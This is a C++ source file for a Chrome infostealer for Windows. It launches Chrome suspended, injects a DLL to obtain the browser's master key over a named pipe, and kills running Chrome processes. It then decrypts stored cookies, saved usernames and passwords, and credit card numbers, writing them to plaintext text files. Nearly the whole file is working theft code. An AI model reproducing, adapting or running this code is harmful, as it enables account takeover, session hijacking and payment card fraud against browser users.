#include <iostream>
#include <windows.h>
#include <tlhelp32.h>
#include <vector>
#include <fstream>
#include <string>
#include <bcrypt.h>
#include <filesystem>

#include "proc.h"
#include "dll-injector.h"
#include "sqlite3.h"
#pragma comment(lib, "bcrypt.lib")

std::string DecryptAES_GCM(const std::vector<BYTE>& encryptedData, const std::vector<BYTE>& masterKey)
{
    if (encryptedData.size() < 3 + 12 + 16) return "";
    std::vector<BYTE> iv(encryptedData.begin() + 3, encryptedData.begin() + 3 + 12);
    std::vector<BYTE> ciphertext(encryptedData.begin() + 15, encryptedData.end());

    BCRYPT_ALG_HANDLE hAlg = NULL;
    BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_AES_ALGORITHM, MS_PRIMITIVE_PROVIDER, 0);
    BCryptSetProperty(hAlg, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_GCM, sizeof(BCRYPT_CHAIN_MODE_GCM), 0);

    BCRYPT_KEY_HANDLE hKey = NULL;
    BCryptGenerateSymmetricKey(hAlg, &hKey, NULL, 0, (PUCHAR)masterKey.data(), (ULONG)masterKey.size(), 0);

    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO authInfo;
    BCRYPT_INIT_AUTH_MODE_INFO(authInfo);

    ULONG tagLen = 16;
    ULONG cipherLen = (ULONG)ciphertext.size() - tagLen;
    std::vector<BYTE> tag(ciphertext.end() - tagLen, ciphertext.end());
    std::vector<BYTE> realCipher(ciphertext.begin(), ciphertext.end() - tagLen);

    authInfo.pbNonce = iv.data();
    authInfo.cbNonce = (ULONG)iv.size();
    authInfo.pbTag = tag.data();
    authInfo.cbTag = tagLen;

    std::vector<BYTE> plaintext(cipherLen);
    ULONG resultLen = 0;

    NTSTATUS status = BCryptDecrypt(
        hKey,
        realCipher.data(), cipherLen,
        &authInfo,
        NULL, 0, 
        plaintext.data(), (ULONG)plaintext.size(),
        &resultLen,
        0
    );

    BCryptDestroyKey(hKey);
    BCryptCloseAlgorithmProvider(hAlg, 0);

    if (status >= 0) { 
        return std::string(plaintext.begin(), plaintext.end());
    }

    return "";
}

void KillChromeProcess() {
    std::cout << "[*] Looking for chrome.exe to terminate...\n";
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        std::cerr << "[-] Failed to create snapshot.\n";
        return;
    }
    PROCESSENTRY32 pe32;
    pe32.dwSize = sizeof(PROCESSENTRY32);

    if (Process32First(hSnapshot, &pe32)) {
        do {
            if (_wcsicmp(pe32.szExeFile, L"chrome.exe") == 0) {
                HANDLE hProcess = OpenProcess(PROCESS_TERMINATE, FALSE, pe32.th32ProcessID);
                if (hProcess != NULL) {
                    if (TerminateProcess(hProcess, 1)) {
                        std::cout << "[+] Killed chrome.exe (PID: " << pe32.th32ProcessID << ")\n";
                    }
                    else {
                        std::cerr << "[-] Failed to kill PID " << pe32.th32ProcessID << " (Error: " << GetLastError() << ")\n";
                    }
                    CloseHandle(hProcess);
                }
            }
        } while (Process32Next(hSnapshot, &pe32));
    }
    CloseHandle(hSnapshot);
}

void ReadAndDecryptBrowser(const std::string& dbPath, const std::vector<BYTE>& masterKey)
{
    char tempPathBuffer[MAX_PATH];
    if (GetTempPathA(MAX_PATH, tempPathBuffer) == 0) {
        std::cerr << "[-] Failed to get temp path." << std::endl;
        return;
    }
    std::string tempDbPath = std::string(tempPathBuffer) + "cookies_tmp.db";

    if (!CopyFileA(dbPath.c_str(), tempDbPath.c_str(), FALSE)) {
        std::cerr << "[-] Failed to copy database." << std::endl;
        std::cerr << "[-] Error Code: " << GetLastError() << std::endl;
        return;
    }
    sqlite3* db;

    if (sqlite3_open(tempDbPath.c_str(), &db) != SQLITE_OK) {
        std::cerr << "[-] Cannot open database: " << sqlite3_errmsg(db) << std::endl;
        return;
    }
    std::string fileName = "";
    std::string value1 = "";
    std::string value2 = "";
    std::string value3 = "";

    const char* sql = nullptr;
    if (dbPath.find("Cookies") != std::string::npos) {
        sql = "SELECT host_key, name, encrypted_value FROM cookies";
        fileName = "cookies.txt";
        value1 = "Host";
        value2 = "Name";
        value3 = "Value";
    }
    else if (dbPath.find("Login Data") != std::string::npos) {
        sql = "SELECT origin_url, username_value, password_value FROM logins";
        fileName = "logindata.txt";
        value1 = "URL";
        value2 = "Username";
        value3 = "Password";
    }
    else if (dbPath.find("Web Data") != std::string::npos) {
        sql = "SELECT name_on_card, expiration_month || '/' || expiration_year, card_number_encrypted FROM credit_cards";
        fileName = "credit.txt";
        value1 = "Name";
        value2 = "Expire";
        value3 = "Card number";
    }
    else {
        std::cout << "[-] Failed to find Browser Data";
        return;
    }
    sqlite3_stmt* stmt;

    if (sqlite3_prepare_v2(db, sql, -1, &stmt, NULL) != SQLITE_OK) {
        std::cerr << "[-] Failed to prepare SQL statement: " << sqlite3_errmsg(db) << std::endl;
        sqlite3_close(db);
        return;
    }

    std::cout << "\n[+] Scanning Cookies...\n";
    std::ofstream outFile(fileName, std::ios::app);
    while (sqlite3_step(stmt) == SQLITE_ROW) {
        const char* host = (const char*)sqlite3_column_text(stmt, 0);
        const char* name = (const char*)sqlite3_column_text(stmt, 1);
        const char* password = (const char*)sqlite3_column_text(stmt, 2);
        //std::cout << host << " " << name << " " << password << std::endl;
            int blobSize = sqlite3_column_bytes(stmt, 2);
        const BYTE* blobData = (const BYTE*)sqlite3_column_blob(stmt, 2);

        std::vector<BYTE> encryptedBlob(blobData, blobData + blobSize);
        std::string decryptedValue = DecryptAES_GCM(encryptedBlob, masterKey);
        if (fileName == "cookies.txt") decryptedValue = decryptedValue.substr(32);
        if (!decryptedValue.empty()) {
            outFile << value1 << " " << (host ? host : "NULL") << "\n";
            outFile << value2 << " " << (name ? name : "NULL") << "\n";
            outFile << value3 << " " << decryptedValue << "\n";
            outFile << "--------------------------------\n";
        }
    }

    std::cout << "[+] Successfull, saved in " << fileName << std::endl;

    if (outFile.is_open()) outFile.close();
    sqlite3_finalize(stmt);
    sqlite3_close(db);
    if (!DeleteFileA(tempDbPath.c_str())) {
        std::cerr << "[!] Warning: Could not delete temp file." << std::endl;
    }
}

std::string GetAppData(std::string type) {
    char path[MAX_PATH];
    DWORD result = GetEnvironmentVariableA("LOCALAPPDATA", path, MAX_PATH);

    if (result == 0) {
        return "";
    }
    if(type == "cookies") {
		lstrcatA(path, "\\Google\\Chrome\\User Data\\Default\\Network\\Cookies");
    }
    else if(type == "logindata") {
        lstrcatA(path, "\\Google\\Chrome\\User Data\\Default\\Login Data");
    }
    else if(type == "webdata") {
        lstrcatA(path, "\\Google\\Chrome\\User Data\\Default\\Web Data");
    }

    if (!std::filesystem::exists(path))
    {
        throw std::runtime_error("[-] Web browser file not found: " + type);
    }

    return path;
}

int main() {
    const std::string targetProcessPath = "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe";
    std::string dllPath = ".\\DLL-show.dll";
    if (!std::filesystem::exists(dllPath)) {
        dllPath = "..\\x64\\Release\\DLL-show.dll";
    }
    if (!std::filesystem::exists(dllPath)) {
        std::cout << "[-] Unfound DLL";
        return 0;
    }
    HANDLE hPipe = CreateNamedPipeA(
        "\\\\.\\pipe\\ChromeKeyPipe", 
        PIPE_ACCESS_INBOUND,          
        PIPE_TYPE_BYTE | PIPE_WAIT,   
        1,                            
        0,                            
        1024,                         
        0,                            
        NULL
    );

    if (hPipe == INVALID_HANDLE_VALUE) {
        std::cerr << "[-] Failed to create pipe." << std::endl;
        return 1;
    }

    std::cout << "[*] Create process: chrome.exe..." << std::endl;

    HANDLE hProcess = NULL;
    HANDLE hThread = NULL;

    DWORD pid = CreateChromeProcess(targetProcessPath, true, hProcess, hThread);

    if (pid == 0) {
        std::cerr << "[-] Process not created!" << std::endl;
        return 1;
    }
    std::cout << "[+] New Chrome Process with PID: " << pid << std::endl;

    if (hProcess == NULL) {
        std::cerr << "[-] Failed to open process. Try running as Administrator." << std::endl;
        return 1;
    }

    std::cout << "[*] Injecting..." << std::endl;
    try {
        InjectByLoadLibrary(hProcess, dllPath);
        std::cout << "[+] Injection sequence completed!" << std::endl;
    }
    catch (...) {
        std::cerr << "[-] Exception occurred during injection." << std::endl;
    }
    std::cout << "[*] Creating Named Pipe to receive data..." << std::endl;

    ResumeThread(hThread);

    std::cout << "[*] Waiting for DLL to send the Key..." << std::endl;
    char buffer[1024];
    DWORD bytesRead;
    if (ConnectNamedPipe(hPipe, NULL) != FALSE) {
        if (ReadFile(hPipe, buffer, sizeof(buffer) - 1, &bytesRead, NULL)) {
            buffer[bytesRead] = '\0'; 
            std::cout << "[SUCCESS] RECEIVED KEY FROM CHROME:\n";
            std::cout << buffer << "\n"; 
        }
    }

    CloseHandle(hThread);
    CloseHandle(hProcess);

	if (buffer[0] == '\0') {
        std::cout << "[-] No data received from the pipe." << std::endl;
    }
    else {
		std::cout << "[+] Data received successfully." << std::endl;
    }

    
	std::cout << "[*] Processing Database..." << std::endl;

    std::string chromeCookiePath = GetAppData("cookies");
	std::string chromeLoginDataPath = GetAppData("logindata");
	std::string chromeWebDataPath = GetAppData("webdata");
	std::cout << "[*] Copying Cookies DB to temporary location..." << std::endl;
	std::cout << "[*] Cookies Path: " << chromeCookiePath << std::endl;
    std::cout << "[*] Login Data Path: " << chromeLoginDataPath << std::endl;
    std::cout << "[*] Web Data Path: " << chromeWebDataPath << std::endl;

    std::vector<BYTE> masterKey(buffer, buffer + bytesRead);

    if (masterKey.size() == 32) {
        std::cout << "[+] Master Key received (32 bytes). Decrypting...\n";
        KillChromeProcess();
        Sleep(1000);
        ReadAndDecryptBrowser(chromeLoginDataPath, masterKey);
        ReadAndDecryptBrowser(chromeWebDataPath, masterKey);
        ReadAndDecryptBrowser(chromeCookiePath, masterKey);
    }
    else {
        std::cout << "[-] Invalid Key Length: " << masterKey.size() << "\n";
    }
    std::cout << "\nPress Enter to exit...";
    std::cin.get();
    return 0;
}